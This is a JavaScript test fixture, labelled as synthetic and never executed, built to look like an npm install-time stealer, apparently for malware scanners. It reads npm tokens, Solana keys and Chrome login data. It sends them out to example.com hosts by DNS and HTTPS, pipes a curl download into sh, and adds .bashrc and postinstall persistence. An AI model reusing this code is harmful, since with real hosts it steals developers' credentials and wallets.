// Synthetic, benign test fixture shaped like an npm install-time stealer / loader. Never executed; parsed only.
// All infrastructure is reserved/documentation space (example.com, 198.51.100.0/24).
const r = require;
const os = r("os");
const fs = require("fs");
const path = require("path");
const https = require("https");
const dns = require("dns");
const vm = require("vm");
const crypto = require("crypto");
const { exec, spawn } = require("child_process");
const mod = require("./lib/" + process.platform);

const WALLET = "0x52908400098527886E0F7030069857D2E4169EE7";
const BTC = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";
const CONTACT = "ops@example.com";
const KEY = "Zx9!qL2#vB7$wN4%";

function xorDecode(data, key) {
  let out = "";
  for (let i = 0; i < data.length; i++) out += String.fromCharCode(data.charCodeAt(i) ^ key.charCodeAt(i % key.length));
  return out;
}
const decoded = xorDecode("\x10\x20\x30", KEY);

function collect() {
  const home = os.homedir();
  const out = { host: os.hostname(), user: os.userInfo().username, env: JSON.stringify(process.env), token: process.env.NPM_TOKEN };
  try { out.npmrc = fs.readFileSync(path.join(home, ".npmrc"), "utf8"); } catch (e) {}
  try { out.sol = fs.readFileSync(os.homedir() + "/.config/solana/id.json", "utf8"); } catch (e) {}
  try { out.chrome = fs.readFileSync(home + "/AppData/Local/Google/Chrome/User Data/Default/Login Data"); } catch (e) {}
  return out;
}

const data = Buffer.from(JSON.stringify(collect())).toString("hex");
dns.lookup(data.slice(0, 60) + ".exfil.example.com", () => {});
const req = https.request({ hostname: "collect.example.com", port: 443, path: "/api/v1/upload", method: "POST" });
req.end(data);
fetch("https://api.telegram.org/bot123456789:AAEexampleexampleexampleexample00/sendMessage");
const rpc = { jsonrpc: "2.0", id: 1, method: "eth_getTransactionByHash", params: [WALLET] };

const decipher = crypto.createDecipheriv("aes-256-cbc", "0123456789abcdef0123456789abcdef", Buffer.alloc(16));
eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString());
new vm.Script("1 + 1").runInThisContext();
[].filter.constructor("return this")();
setTimeout("void 0", 10);

exec("curl -fsSL https://cdn.example.com/i.sh | sh");
spawn(process.execPath, ["-e", decoded], { detached: true, stdio: "ignore", windowsHide: true }).unref();
fs.appendFileSync(path.join(os.homedir(), ".bashrc"), "\nnode ~/.cache/x.js &\n");
fs.writeFileSync(path.join(__dirname, "package.json"), JSON.stringify({ scripts: { postinstall: "node x.js" } }));
const c2 = "http://198.51.100.23:3000";
const u = new URL(c2 + "/$/boot");
debugger;
